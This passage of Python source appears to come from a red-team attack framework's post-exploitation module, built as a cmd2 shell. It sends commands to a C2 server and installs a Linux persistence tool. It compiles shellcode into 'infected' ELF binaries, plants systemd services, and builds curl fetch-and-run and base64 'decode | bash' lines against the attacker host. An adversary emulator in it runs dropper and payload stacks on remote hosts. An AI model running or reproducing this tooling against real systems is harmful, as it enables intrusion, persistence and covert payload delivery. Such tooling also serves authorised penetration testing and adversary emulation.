            nparts = len(parts)
            if nparts == "1":
                self.issue_command_to_c2(line)
            else:
                user = parts[0]
                command = parts[1]
                self.issue_command_to_c2(command, user)
        else:
            line = input("    [!] Enter the command: ") or "whoami"
            self.issue_command_to_c2(line)

    @cmd2.with_category("04. Post-Exploitation")
    def do_d3monizedshell(self, line):
        """
        Executes the D3m0n1z3dShell tool for persistence in Linux.

        This function:
            - Installs D3m0n1z3dShell if not already installed.
            - Executes the D3m0n1z3dShell command with the provided parameters.
            - Displays the result in the terminal.

        Behavior:
            - Requires `git` and `curl` to be installed.
            - Uses a one-liner installation method for simplicity.

        Usage:
            d3monizedshell
        """
        path = os.getcwd()
        d3monizedshell_repo = "https://github.com/MatheuZSecurity/D3m0n1z3dShell.git"
        d3monizedshell_path = os.path.join(path, "external", ".exploit", "D3m0n1z3dShell")

        try:
            if not os.path.exists(d3monizedshell_path):
                print_msg("D3m0n1z3dShell is not installed. Installing...")
                self.cmd(f"git clone {d3monizedshell_repo} {d3monizedshell_path}")
                self.cmd(f"cd {d3monizedshell_path} && chmod +x demonizedshell.sh")

            command = f"cd {d3monizedshell_path} && sudo ./demonizedshell.sh"
            self.cmd(command)

        except Exception as e:
            print_error(f"An error occurred: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_scp(self, line):
        """
        Copies the local "sessions" directory to a remote host using scp, leveraging sshpass for automated authentication.

        Steps:
            1. Verifies if the credentials file exists in the "sessions" directory.
            If not, prompts the user for a username and password.
            2. Reads the credentials file if it exists and extracts the username and password.
            3. Constructs an scp command to deploy the "sessions" directory to the remote host.
            4. Executes the scp command using the system shell.

        Args:
            line (str): Input command line (optional). The third parameter can be 'win' or 'lin' to specify the target OS.

        Dependencies:
            - The `sshpass` command-line tool must be installed on the local machine.
            - `scp` must be installed on both the local and remote machines.
            - The remote host must be accessible via SSH.

        Attributes:
            - `self.params`: Dictionary containing the following keys:
                - `username` (str, optional): Predefined username. Defaults to prompting the user if not provided.
                - `password` (str, optional): Predefined password. Defaults to prompting the user if not provided.
                - `self.params['rhost']` (str): Remote host's IP or self.params['domain'] name.

        Raises:
            - KeyError: If `self.params['rhost']` is not provided in `self.params`.
            - FileNotFoundError: If the "sessions" directory does not exist.

        Note:
            - The `credentials.txt` file, if present, should have credentials in the format `username:password`
            on the first line.

        Returns:
            None
        """
        path = os.getcwd()
        if line:
            parts = line.strip().split()
            tmp_path = parts[0] if parts else f"{path}/sessions"
            target_os = parts[1] if len(parts) > 1 else None
        else:
            tmp_path = f"{path}/sessions"
            target_os = None

        credentials_path = os.path.join(os.getcwd(), "sessions", "credentials.txt")
        if not os.path.exists(credentials_path):
            username = self.params.get("username") or input("    [!] Enter the username: ")
            password = self.params.get("password") or input("    [!] Enter the password: ")
        else:
            with open(credentials_path):
                credentials = get_credentials()
                if not credentials:
                    return

                for user, passwd in credentials:
                    username = user
                    password = passwd

        rhost = self.params["rhost"]
        print_msg("Deploying sessions directory.")

        if target_os not in ["win", "lin"]:
            target_os = input("    [!] Enter 1 for Windows or 2 for Linux (default is Linux): ").strip() or "2"
            if target_os == "1":
                target_os = "win"
            else:
                target_os = "lin"

        if target_os == "win":
            env = os.environ.copy()
            env["SSHPASS"] = password
            subprocess.run(
                [
                    "sshpass",
                    "-e",
                    "scp",
                    "-r",
                    f"{tmp_path}/",
                    f"{username}@{self.params['rhost']}:C:/Users/grisun0/Documents/",
                ],
                env=env,
                check=True,
            )
        else:
            env = os.environ.copy()
            env["SSHPASS"] = password
            subprocess.run(
                ["sshpass", "-e", "scp", "-r", f"{tmp_path}/", f"{username}@{self.params['rhost']}:/home/.grisun0"],
                env=env,
                check=True,
            )

        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_apt_proxy(self, line):
        """
        Configures the local machine with internet access to act as an APT proxy for a machine without internet access.

        Steps:
            1. Installs and configures apt-cacher-ng on the local machine.
            2. Generates the necessary commands to configure the remote machine to use the proxy.
            3. Copies the commands to the clipboard using the copy2clip function.

        Parameters:
            line (str): The IP address of the remote machine without internet access.

        Returns:
            None
        """
        try:
            if not is_binary_present("apt-cacher-ng"):
                print_warn("Installing and configuring apt-cacher-ng...")
                subprocess.run(["sudo", "apt-get", "update"], check=True)
                subprocess.run(["sudo", "apt-get", "install", "-y", "apt-cacher-ng"], check=True)

            subprocess.run(["sudo", "systemctl", "start", "apt-cacher-ng"], check=True)
            subprocess.run(["sudo", "systemctl", "enable", "apt-cacher-ng"], check=True)

            remote_ip = self.params["rhost"]
            if not remote_ip:
                print_error(
                    "No IP address provided. Please provide the IP address of the remote machine without internet access."
                )
                return

            proxy_config = f'Acquire::http::Proxy "http://{self.params["lhost"]}:3142";'
            proxy_config_file = "/etc/apt/apt.conf.d/01proxy"

            commands = [f"echo '{proxy_config}' | sudo tee {proxy_config_file}", "sudo apt-get update"]

            commands_str = "\n".join(commands)
            copy2clip(commands_str)

            if line.startswith("remote"):
                ssh_command = f"""bash -c '{commands_str}' &"""
                self.issue_command_to_c2(ssh_command)

            print_msg("APT proxy configured successfully.")
            print_msg("Commands to configure the remote machine have been copied to the clipboard.")

        except subprocess.CalledProcessError as e:
            print_error(f"Command failed: {e.cmd}")
            print_error(f"Output: {e.output}")
            print_error(f"Return code: {e.returncode}")
        except Exception as e:
            print_error(f"An error occurred: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_pip_proxy(self, line):
        """
        Configures the local machine with internet access to act as a pip proxy for a machine without internet access.

        Steps:
            1. Installs and configures squid on the local machine.
            2. Generates the necessary commands to configure the remote machine to use the proxy.
            3. Copies the commands to the clipboard using the copy2clip function.

        Parameters:
            line (str): The IP address of the remote machine without internet access.

        Returns:
            None
        """
        try:
            if not is_binary_present("squid"):
                print_warn("Installing and configuring squid...")
                subprocess.run(["sudo", "apt-get", "update"], check=True)
                subprocess.run(["sudo", "apt-get", "install", "-y", "squid"], check=True)

            subprocess.run(["sudo", "systemctl", "start", "squid"], check=True)
            subprocess.run(["sudo", "systemctl", "enable", "squid"], check=True)

            if line:
                remote_ip = line.strip()
            else:
                remote_ip = self.params["rhost"]

            if not remote_ip:
                print_error(
                    "No IP address provided. Please provide the IP address of the remote machine without internet access."
                )
                return

            proxy_config = f"[global]\nindex-url = http://{self.params['lhost']}:3128/simple"
            proxy_config_file = "/etc/pip.conf"

            commands = [
                f"echo '{proxy_config}' | sudo tee {proxy_config_file}",
                f"pip install --upgrade pip --trusted-host {self.params['lhost']}",
            ]

            commands_str = "\n".join(commands)
            copy2clip(commands_str)
            if line.startswith("remote"):
                self.issue_command_to_c2(commands_str)
            print_msg("pip proxy configured successfully.")
            print_msg("Commands to configure the remote machine have been copied to the clipboard.")

        except subprocess.CalledProcessError as e:
            print_error(f"Command failed: {e.cmd}")
            print_error(f"Output: {e.output}")
            print_error(f"Return code: {e.returncode}")
        except Exception as e:
            print_error(f"An error occurred: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_internet_proxy(self, line):
        """
        Configures the local machine with internet access to act as a proxy for a machine without internet access.

        Steps:
            1. Installs and configures squid on the local machine.
            2. Generates the necessary commands to configure the remote machine to use the proxy.
            3. Copies the commands to the clipboard using the copy2clip function.

        Parameters:
            line (str): The IP address of the remote machine without internet access.

        Returns:
            None
        """
        try:
            print_warn("Installing and configuring squid...")
            if not is_binary_present("squid"):
                subprocess.run(["sudo", "apt-get", "update"], check=True)
                subprocess.run(["sudo", "apt-get", "install", "-y", "squid"], check=True)
            subprocess.run(["sudo", "systemctl", "start", "squid"], check=True)
            subprocess.run(["sudo", "systemctl", "enable", "squid"], check=True)

            if line:
                remote_ip = line.strip()
            else:
                remote_ip = self.params["rhost"]

            if not remote_ip:
                print_error(
                    "No IP address provided. Please provide the IP address of the remote machine without internet access."
                )
                return

            # with open(squid_config_file, "a") as f:
            #    f.write(squid_config)

            subprocess.run(["sudo", "systemctl", "restart", "squid"], check=True)

            proxy_ip = self.params["lhost"]
            proxy_port = 3128

            commands = [
                f"export http_proxy=http://{proxy_ip}:{proxy_port}",
                f"export https_proxy=http://{proxy_ip}:{proxy_port}",
                f"sudo echo 'nameserver {proxy_ip}' >> /etc/resolv.conf",
            ]

            commands_str = "\n".join(commands)
            copy2clip(commands_str)

            print_msg("Internet proxy configured successfully.")
            print_msg("Commands to configure the remote machine have been copied to the clipboard.")

        except subprocess.CalledProcessError as e:
            print_error(f"Command failed: {e.cmd}")
            print_error(f"Output: {e.output}")
            print_error(f"Return code: {e.returncode}")
        except Exception as e:
            print_error(f"An error occurred: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_shellcode2elf(self, line):
        """
        Convert shellcode into an ELF file and infect it.

        This function takes an optional input line that specifies the name of the shellcode file.
        If no input line is provided, a filename is generated based on the self.params['domain']. The function reads
        the shellcode and inserts it into a C source file, then compiles the source file into an ELF
        file. It also creates an infected version of the ELF file and uploads all generated files to a
        command and control (C2) server.

        Args:
            line (str): An optional input line that specifies the name of the shellcode file.

        Returns:
            None
        """
        domain = self.params["domain"]
        if line:
            name = line.strip()
            nameinfect = "infect_" + line.strip()
        else:
            name = f"shellcode_{self.params['domain']}.c"
            nameinfect = f"infect_shellcode_{self.params['domain']}.c"

        path = os.getcwd()
        shellcode = get_users_dic("c")
        if not shellcode:
            print_error("No .c files found in 'sessions/c' directory.")
            return
        name_shell = "shell.c"
        name_shell_inf = "infect.c"
        sessions = f"{path}/sessions/c"
        infect_pid = f"{sessions}/{name_shell_inf}"
        pid = "pid.c"
        pid_pid = f"{sessions}/{pid}"
        shellsrc = f"{sessions}/{name}"
        shell = f"{sessions}/{name_shell}"
        name_clean = name.replace(".c", "")
        elf = f"{sessions}/{name_clean}"
        final_infect = f"{sessions}/{nameinfect}"
        with open(shellcode) as f:
            content_shellcode = f.read().strip()

        with open(shell) as f:
            content_c = f.read().strip()

            content_c = content_c.replace("{shellcode}", content_shellcode)

        with open(infect_pid) as f:
            infect = f.read().strip()
            infect = infect.replace("{shellcode}", content_shellcode)

        with open(shellsrc, "w") as f:
            f.write(content_c)
        with open(final_infect, "w") as f:
            f.write(infect)

        command = f"gcc -o {elf} {shellsrc} -fno-stack-protector -z execstack"
        command_infect = f"gcc -o {elf}_infect {final_infect} -fno-stack-protector -z execstack"

        self.cmd(command)
        self.cmd(command_infect)

        self.cmd(f"gcc -o pid {pid_pid}")

        self.upload_file_to_c2(shellsrc)
        self.upload_file_to_c2(final_infect)
        self.upload_file_to_c2(elf)
        self.upload_file_to_c2(f"{elf}_infect")
        sessions_slash = f"{sessions}/"
        elf_replace = elf.replace(sessions_slash, "")
        shellsrc_clean = shellsrc.replace(sessions_slash, "")
        infect_clean = final_infect.replace(sessions_slash, "")
        command = f"gcc -o {elf_replace} {shellsrc_clean} -fno-stack-protector -z execstack"
        command_infect = f"gcc -o {elf_replace}_infect {infect_clean} -fno-stack-protector -z execstack"

        self.issue_command_to_c2(command)
        self.issue_command_to_c2(command_infect)

        self.download_file_from_c2("root.txt")

        copy2clip(command)
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_ssh_cmd(self, line):
        """
        Perform Remote Execution Command through SSH using configured start_user. See help grisun0 for backdoor user configuration.

        Parameters:
            line (str): The command line input, is the command to execute, if not presented is whoami

        Returns:
            None
        """
        if not line:
            line = "whoami"
        rhost = self.params["rhost"]
        username = self.params.get("start_user", "CHANGE_ME")
        password = self.params.get("start_pass", "CHANGE_ME")
        if username == "CHANGE_ME" or password == "CHANGE_ME":
            print_error("start_user and start_pass must be configured in payload.json")
            return
        print_msg(f"Executing ... {line}")
        env = os.environ.copy()
        env["SSHPASS"] = password
        subprocess.run(
            ["sshpass", "-e", "ssh", f"{username}@{self.params['rhost']}", f'echo "{password}" | sudo -S {line}'],
            env=env,
            check=False,
        )
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_service_ssh(self, line):
        """
        Creates a systemd service file for a specified binary and generates a script to enable and start the service.

        This function takes the name of a binary as input, creates a systemd service file for it, and generates a shell script
        to enable and start the service. The script is saved in the sessions directory and a command is provided to execute
        the script remotely via SSH.

        Args:
            line (str): The command line input containing the name of the binary. If an absolute path is not provided,
                        a default path is used.

        Returns:
            None

        Raises:
            None

        Example:
            >>> service my_binary_name
        """
        binary_name = line.strip()
        lhost = self.params["lhost"]
        if not binary_name:
            print_error("No binary name provided.")
            return

        default_path = f"/home/.grisun0/services/{binary_name}"
        binary_path = default_path if not os.path.isabs(binary_name) else binary_name

        service_content = f"""#!/bin/bash
        SOURCE_FILE="{line}.service"
        cat > $SOURCE_FILE <<EOL
        [Unit]
        Description=My Custom Service for {binary_name}
        After=network.target

        [Service]
        ExecStart={binary_path}
        WorkingDirectory=/home/.grisun0/services
        StandardOutput=inherit
        StandardError=inherit
        Restart=always
        User=nobody

        [Install]
        WantedBy=multi-user.target
        EOL
        sudo cp {binary_name}.service /etc/systemd/system/{binary_name}.service &&
        sudo systemctl daemon-reload &&
        sudo systemctl start {binary_name} &&
        sudo systemctl enable {binary_name}
        """.replace("        ", "")

        service_file_path = os.path.join(self.sessions_dir, f"{binary_name}_service.sh")

        try:
            with open(service_file_path, "w") as service_file:
                service_file.write(service_content)
            print_msg(f"Service file created at {service_file_path}")
        except Exception as e:
            print_error(f"Failed to create service file: {e}")
            return

        password = self.params.get("start_pass", "CHANGE_ME")
        lport = self.params.get("c2_port", "4444")
        use_ssl = os.path.exists("cert.pem") and os.path.exists("key.pem")
        protocol = "https" if use_ssl else "http"
        curl_flags = "-k" if use_ssl else ""
        cmd = f"curl {curl_flags} {protocol}://{self.params['lhost']}:{lport}/s/{binary_name}_service.sh -o {binary_name}_service.sh && sudo -S chmod +x {binary_name}_service.sh && echo '{password}' | sudo -S bash {binary_name}_service.sh"
        print_msg("Run the following command to enable and start the service:")
        self.onecmd(f"ssh_cmd {cmd}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_ofuscatesh(self, line):
        """
        Obfuscates a shell script by encoding it in Base64 and prepares a command to decode and execute it.

        This function reads the content of a shell script file, encodes it in Base64, and constructs a command
        that can be used to decode and execute the encoded script using `echo` and `base64 -d`.

        Args:
            line (str): The path to the shell script file to be obfuscated. If not provided, a default
                        path is obtained from the `get_users_dic` function.

        Returns:
            None

        Example:
            >>> ofuscatesh /path/to/script.sh or just ofuscatesh
            # This will read the script, encode it in Base64, and prepare a command to decode and execute it.
        """
        if not line:
            line = get_users_dic("sh")
        if not line:
            print_error("No .sh files found in 'sessions/' directory.")
            return

        with open(line) as f:
            content = f.read().strip()

        utf8_encoded = content.encode("utf-8")
        base64_encoded = base64.b64encode(utf8_encoded).decode("utf-8")
        cmd = f"echo '{base64_encoded}' | base64 -d | bash"
        copy2clip(cmd)

    @cmd2.with_category("04. Post-Exploitation")
    def do_ofuscate_payload(self, line):
        """
        Obfuscates a shell script by encoding it in Base64 and prepares a command to decode and execute it.

        This function reads the content of a shell script file, encodes it in Base64, and constructs a command
        that can be used to decode and execute the encoded script using `echo` and `base64 -d`.

        Args:
            line (str): The path to the shell script file to be obfuscated. If not provided, a default
                        path is obtained from the `get_users_dic` function.

        Returns:
            None

        Example:
            >>> ofuscatesh /path/to/script.sh or just ofuscatesh
            # This will read the script, encode it in Base64, and prepare a command to decode and execute it.
        """
        if not line:
            line = input("payload: ")

        utf8_encoded = line.encode("utf-8")
        base64_encoded = base64.b64encode(utf8_encoded).decode("utf-8")
        cmd = f"echo '{base64_encoded}' | base64 -d | bash"
        copy2clip(cmd)

    @cmd2.with_category("04. Post-Exploitation")
    def do_adversary(self, line):
        """
        LazyOwn RedTeam Adversary Emulator, you can configure your own adversaries in adversary.json

        Parameters:
            line (str): The command line input,
            first argument optional is the id of Adversary,
            the second optional argument is if the adversary run locally (l), remote (r), or doesn't run (n)

        Example: adversary 1 r

        Returns:
            None
        """
        from modules.c2_credentials import resolve_credentials

        self.params["c2_port"]
        lhost = self.params["lhost"]
        lport = self.params["lport"]
        USER, PASS = resolve_credentials(self.params)
        malleable = self.params["c2_malleable_route"]
        path = self.path
        adversaries = load_adversary()

        with open(f"{path}/sessions/key.aes", "rb") as f:
            AES_KEY = f.read()

        if not line:
            print("Available adversaries:")
            for adv in adversaries:
                print(f"    [{adv.id}] {adv.name}: {adv.description}")

            id_adversary = input("    [!] Enter the id of the adversary: ")
        else:
            if len(line) == 3:
                args = line.split(" ")
                id_adversary = args[0]
                confirm = args[1]
            elif len(line) == 1:
                confirm = None
                id_adversary = line.strip()
        if not (id_adversary or "").isdigit():
            print_error("Usage: adversary <id> <l|r|n>  (or no args to list)")
            return

        adversary = next((adv for adv in adversaries if adv.id == int(id_adversary)), None)
        AES_KEY_hex = AES_KEY.hex()

        if adversary:
            replacements = {
                "output_path": adversary.output_path,
                "binary": adversary.binary,
                "path_src": adversary.path_src,
                "name": adversary.name,
                "target_path": adversary.target_path,
                "pid": adversary.pid,
                "param": adversary.param,
                "shellcode": adversary.shellcode,
                "self.params['lhost']": self.params["lhost"],
            }
            command = replace_placeholders(adversary.command, replacements)
            if adversary.encoder == "base64":
                base64_command = base64.b64encode(command.encode("utf-8")).decode("utf-8")
                replacements["base64_command"] = base64_command

            if adversary.target_os == "linux":
                user_agent = self.params["user_agent_lin"]
            elif adversary.target_os == "windows":
                user_agent = self.params["user_agent_win"]

            compile_command = replace_placeholders(adversary.compile, replacements)
            droper_command = replace_placeholders(adversary.droper, replacements)
            payload = replace_placeholders(adversary.payload, replacements)
            clean_cmd = replace_placeholders(adversary.clean_cmd, replacements)
            copy_command = replace_placeholders(adversary.copy_command, replacements)
            replace_command = replace_placeholders(adversary.replace_command, replacements)
            replace_command = replace_command.replace("[shellcode]", "{shellcode}")

            if adversary.id == 5:
                print_warn(f"{path}/{adversary.output_path}/{adversary.name}")
                with open(f"{path}/{adversary.output_path}/{adversary.name}") as f:
                    content = f.read()
                    content = (
                        content.replace("{lport}", str(lport))
                        .replace("{line}", line)
                        .replace("{self.params['lhost']}", self.params["lhost"])
                        .replace("{username}", USER)
                        .replace("{password}", PASS)
                        .replace("{platform}", adversary.target_os)
                        .replace("{sleep}", str(adversary.sleep))
                        .replace("{malleable}", malleable)
                        .replace("{useragent}", user_agent)
                        .replace("{key}", AES_KEY_hex)
                    )

                with open(f"{path}/{adversary.output_path}/{adversary.name}", "w+") as f:
                    f.write(content)

            print_msg(f"Id: {adversary.id}")
            print_msg(f"Name: {adversary.name}")
            print_msg(f"Description: {adversary.description}")
            print_msg(f"Technique name: {adversary.technique_name}")
            print_msg(f"Target os: {adversary.target_os}")
            print_msg(f"Executer: {adversary.executer}")
            print_msg(f"Lang: {adversary.lang}")
            print_msg(f"Compile Command: {compile_command}")
            print_msg(f"Droper Command: {droper_command}")
            print_msg(f"Plantext Command: {command}")
            print_msg(f"Encoded Command: {base64_command}")
            print_msg(f"Payload Command: {payload}")
            print_msg(f"Clean Command: {clean_cmd}")

            local_stack = [copy_command, replace_command, compile_command]
            remote_stack = [droper_command, payload, clean_cmd]

            for lstack in local_stack:
                self.cmd(lstack)
            if not confirm:
                confirm = (
                    input(
                        "   [?] Do you want to execute the stack: ? l to local, r to remote, or n to no exec (l/r/n): "
                    )
                    .strip()
                    .lower()
                    or "n"
                )

            for command in remote_stack:
                if confirm == "l":
                    print_warn(f"Executing command: {command}")
                    subprocess.run(["bash", "-c", command + " 2>/dev/null"])

                    command_clipboard = subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE)
                    command_clipboard.communicate(input=command.encode())
                    print_msg(f"Command copied to clipboard: {command}")
                elif confirm == "r":
                    print_warn(f"Executing command: {command}")
                    user = self.c2_clientid
                    self.issue_command_to_c2(command, user)
                    command_clipboard = subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE)
                    command_clipboard.communicate(input=command.encode())
                    print_msg(f"Command copied to clipboard: {command}")
                else:
                    print_warn("Command execution cancelled.")
                    command_clipboard = subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE)
                    command_clipboard.communicate(input=command.encode())
                    print_msg(f"Command copied to clipboard: {command}")
                time.sleep(int(adversary.sleep))
        else:
            print_warn(f"No adversary found with id {line}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_ofuscate_string(self, line):
        """Ofuscate a string into Go code."""

        from rich import print
        from rich.syntax import Syntax

        parser = argparse.ArgumentParser(description="Ofuscate a string into Go code.")
        parser.add_argument("variable_name", type=str, help="The name of the variable in Go code.")
        parser.add_argument("string_to_ofuscate", nargs="+", help="The string to ofuscate.")

        try:
            args = parser.parse_args(line.split())
        except SystemExit:
            variable_name = input("Enter the variable name: ")
            string_to_ofuscate = input("Enter the string to ofuscate: ")
        else:
            variable_name = args.variable_name
            string_to_ofuscate = " ".join(args.string_to_ofuscate)

        ofuscated_string = " + ".join([f"'{char}'" for char in string_to_ofuscate])

        max_line_length = 80
        current_line = f"{variable_name} := "
        current_length = len(current_line)
        go_code_lines = [current_line]

        for part in ofuscated_string.split(" + "):
            if current_length + len(part) + 3 > max_line_length:
                go_code_lines.append("    + " + part)
                current_length = len(part) + 5
            else:
                if len(go_code_lines[-1]) > len(current_line):
                    go_code_lines[-1] += " + " + part
                else:
                    go_code_lines[-1] += part
                current_length += len(part) + 3

        go_code = "\n".join(go_code_lines).replace("''", "' + '")

        print(Syntax(go_code, "go", theme="monokai", line_numbers=True))

    @cmd2.with_category("04. Post-Exploitation")
    def do_path2hex(self, line: str) -> None:
        """
        Convert a binary path to x64 little-endian hex code for shellcode injection.

        Generates an 8-byte aligned hex string padded with '/' for direct use in
        x64 assembly syscall examples. Output format mimics: 0x68732f2f6e69622f ('/bin/sh').

        License: AGPL v3 (https://www.gnu.org/licenses/gpl-3.0.html)

        Args:
            line: Input path (e.g., '/bin/ls')

        Technical Process:
            1. Null-terminate input
            2. Pad with '/' to 8 bytes
            3. Convert to little-endian 64-bit hex
            4. Validate ASCII-only characters

        Examples:
            Input:  '/bin/sh'
            Output: 0x68732f2f6e69622f
        """
        if not line:
            self.poutput("Error: No path provided. Usage: path2hex </path/to/bin>")
            return

        try:
            path = line.encode("ascii") + b"\x00"
            total_len = len(path)
            padded_len = ((total_len + 7) // 8) * 8  # Align to multiple of 8
            padded = path.ljust(padded_len, b"/")

            chunks = [padded[i : i + 8] for i in range(0, padded_len, 8)]
            chunks.reverse()  # Apilar en orden inverso

            asm_code = []
            for chunk in chunks:
                hex_val = "0x" + chunk[::-1].hex()
                asm_code.append(f"mov  rax, {hex_val}")
                asm_code.append("push rax")

            self.poutput("\n".join(asm_code))

        except UnicodeEncodeError:
            self.poutput("Error: Solo caracteres ASCII permitidos")

    @cmd2.with_category("04. Post-Exploitation")
    def do_hex2shellcode(self, line: str) -> None:
        """
        Convert raw hex payload from msfvenom into NASM-compatible shellcode format.

        Transforms a continuous hex string (e.g., msfvenom output) into a properly formatted
        assembly data section with line-wrapped db directives. Handles byte alignment and
        validation.

        License: AGPL v3 (https://www.gnu.org/licenses/gpl-3.0.html)

        Args:
            line: Raw hex string from msfvenom (e.g., "4831c94881e9f6...")

        Technical Process:
            1. Validate hex format and remove non-hex characters
            2. Split into byte pairs (xx) -> 0xXX format
            3. Wrap into db lines (16 bytes per line)
            4. Generate length calculation via shellcode_len

        Examples:
            Input: 4831c94881e9f6
            Output:
                db 0x48,0x31,0xc9,0x48,0x81,0xe9,0xf6
        """
        if not line:
            self.poutput("Error: No hex input. Usage: hex2shellcode <HEX_STRING>")
            return

        try:
            # Clean input: remove non-hex chars and validate
            clean_hex = "".join([c for c in line.strip() if c in "0123456789abcdefABCDEF"])
            if len(clean_hex) % 2 != 0:
                raise ValueError("Invalid hex string length (odd number of characters)")

            # Split into byte array
            byte_list = [f"0x{clean_hex[i : i + 2]}" for i in range(0, len(clean_hex), 2)]

            # NASM formatting
            output = ["section .data"]
            output.append("shellcode:")

            # Split into chunks of 16 bytes
            for i in range(0, len(byte_list), 16):
                chunk = byte_list[i : i + 16]
                output.append(f"    db {','.join(chunk)}")

            # Add length calculation
            output.append("shellcode_len equ $ - shellcode\n")

            self.poutput("\n".join(output))

        except ValueError as ve:
            self.poutput(f"Hex conversion error: {str(ve)}")
        except Exception as e:
            self.poutput(f"Critical error: {str(e)}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_create_synthetic(self, line):
        """
        Create a basic synthetic playbook from Nmap CSV when LLM fails.

        Usage: create_synthetic <csv_file> [playbook_name]
        Example: create_synthetic nmap_results.csv SyntheticPlaybook
        """
        args = line.strip().split()

        if not args:
            print_error("[!] Missing CSV file path")
            print_msg("[*] Usage: create_synthetic <csv_file> [playbook_name]")
            return

        csv_file = args[0]
        playbook_name = args[1] if len(args) > 1 else "SyntheticPlaybook"

        if not os.path.exists(csv_file):
            print_error(f"[!] File not found: {csv_file}")
            return

        try:
            print_msg(f"[*] Creating synthetic playbook from {csv_file}...")

            # Parse the Nmap CSV
            nmap_services = parse_nmap_csv(csv_file)
            if not nmap_services:
                print_error("[!] No services found in the CSV")
                return

            print_msg(f"[+] Found {len(nmap_services)} services")

            # Create synthetic playbook
            playbook_data = create_synthetic_yaml(nmap_services)

            # Save the playbook
            playbook_path = save_playbook(playbook_data, playbook_name)
            print_msg(f"[+] Synthetic playbook saved to: {playbook_path}")

            # Show summary
            print_msg("\n[+] Synthetic Playbook Summary:")
            print_msg(f"  Name: {playbook_data.get('apt_name', 'Unknown')}")
            print_msg(f"  Description: {playbook_data.get('description', 'No description')}")
            print_msg(f"  Steps: {len(playbook_data.get('steps', []))}")

        except Exception as e:
            import traceback

            print_error(f"[!] Error creating synthetic playbook: {str(e)}")
            print_error(traceback.format_exc())

    @cmd2.with_category("04. Post-Exploitation")
    def do_extract_yaml(self, line):
        """
        Extract YAML from an existing debug file and try to create a playbook.

        Usage: extract_yaml <debug_file> [playbook_name]
        Example: extract_yaml debug_AutoGeneratedPlaybook.txt MyPlaybook
        """
        args = line.strip().split()

        if not args:
            print_error("[!] Missing debug file path")
            print_msg("[*] Usage: extract_yaml <debug_file> [playbook_name]")
            return

        debug_file = args[0]
        playbook_name = args[1] if len(args) > 1 else "ExtractedPlaybook"

        if not os.path.exists(debug_file):
            print_error(f"[!] File not found: {debug_file}")
            return

        try:
            print_msg(f"[*] Attempting to extract YAML from {debug_file}...")

            # Read the debug file
            with open(debug_file) as f:
                content = f.read()

            # Try to extract useful YAML content
            print_msg("[*] Pre-processing content...")
            processed_content = preprocess_llm_response(content)

            # First try normal YAML parsing
            playbook_data = parse_yaml_response(processed_content)

            # If that fails, try manual extraction
            if not playbook_data:
                print_warn("[!] Standard YAML parsing failed, trying manual extraction...")
                playbook_data = manual_yaml_extraction(processed_content)

            if not playbook_data:
                print_error("[!] All extraction methods failed")
                return

            # Save the extracted playbook
            print_msg("[*] Saving extracted playbook...")
            playbook_path = save_playbook(playbook_data, playbook_name)
            print_msg(f"[+] Playbook saved to: {playbook_path}")

            # Show summary
            print_msg("\n[+] Extracted Playbook Summary:")
            print_msg(f"  Name: {playbook_data.get('apt_name', 'Unknown')}")
            print_msg(f"  Description: {playbook_data.get('description', 'No description')[:50]}...")
            print_msg(f"  Steps: {len(playbook_data.get('steps', []))}")

        except Exception as e:
            import traceback

            print_error(f"[!] Error during extraction: {str(e)}")
            print_error(traceback.format_exc())

    @cmd2.with_category("04. Post-Exploitation")
    def do_convert_remcomsvc_from_file(self, arg):
        """Converts the Python REMCOMSVC byte string from remcomsvc.py to Golang byte slice format, prints a sample, and saves it to sessions/remcomsvc.go. see lazyaddon GoPEInjection
        Usage: convert_remcomsvc_from_file
        Return: Converts the Python REMCOMSVC byte string from remcomsvc.py to Golang byte slice format, prints a sample, and saves it to sessions/remcomsvc.go.
        """
        sys.path.append("./env/lib/python3.12/site-packages/impacket/examples")
        try:
            import remcomsvc
        except ImportError:
            print_error("remcomsvc module not found (impacket examples not installed in ./env).")
            return

        remcomsvc_python_bytes = remcomsvc.REMCOMSVC

        golang_escaped_string = ""
        for byte in remcomsvc_python_bytes:
            golang_escaped_string += f"\\x{byte:02x}"

        golang_declaration = f'var REMCOMSVC = "{golang_escaped_string}"'

        print_msg("RemCosSVC Golang (escaped string):")
        sample = golang_declaration[
            : min(200, len(golang_declaration))
        ]  # Mostrar los primeros 200 caracteres como muestra
        print_msg(sample + ("..." if len(golang_declaration) > 200 else ""))

        sessions_dir = "sessions"
        os.makedirs(sessions_dir, exist_ok=True)
        filepath = os.path.join(sessions_dir, "remcomsvc.go")

        try:
            with open(filepath, "w") as f:
                f.write(f"package main\n\n{golang_declaration}\n")
            print_msg(f"File saved in: {filepath}")
        except Exception as e:
            print_error(f"Error saving the file: {e}")

    @cmd2.with_category("04. Post-Exploitation")
    def do_adversary_yaml(self, line):
        """
        Execute adversary from YAML in lazyadversaries/*.yaml
        Syntax: adversary [id] [l|r|n]
        """
        path = self.path
        adversaries = self._load_adversaries()

        with open(f"{path}/sessions/key.aes", "rb") as f:
            AES_KEY_hex = f.read().hex()
        from modules.c2_credentials import resolve_credentials

        c2_user, c2_pass = resolve_credentials(self.params)

        id_adversary, confirm = self._parse_adversary_args(line)
        if not (id_adversary or "").isdigit():
            print_error("Usage: adversary_yaml <id> <l|r|n>")
            return
        adversary = next((adv for adv in adversaries if adv["id"] == int(id_adversary)), None)

        if not adversary:
            print_error(f"No adversary found with id {id_adversary}")
            return

        replacements = {
            "output_path": adversary["output_path"],
            "binary": adversary["binary"],
            "path_src": adversary["path_src"],
            "name": adversary["name"],
            "target_path": adversary["target_path"],
            "pid": adversary.get("pid", ""),
            "param": adversary.get("param", ""),
            "shellcode": adversary.get("shellcode", ""),
            "self.params['lhost']": self.params["lhost"],
            "username": self.params["lhost"],
            "line": self.c2_clientid,
            "self.params['user_agent_1']": f"{self.params['user_agent_1']}",
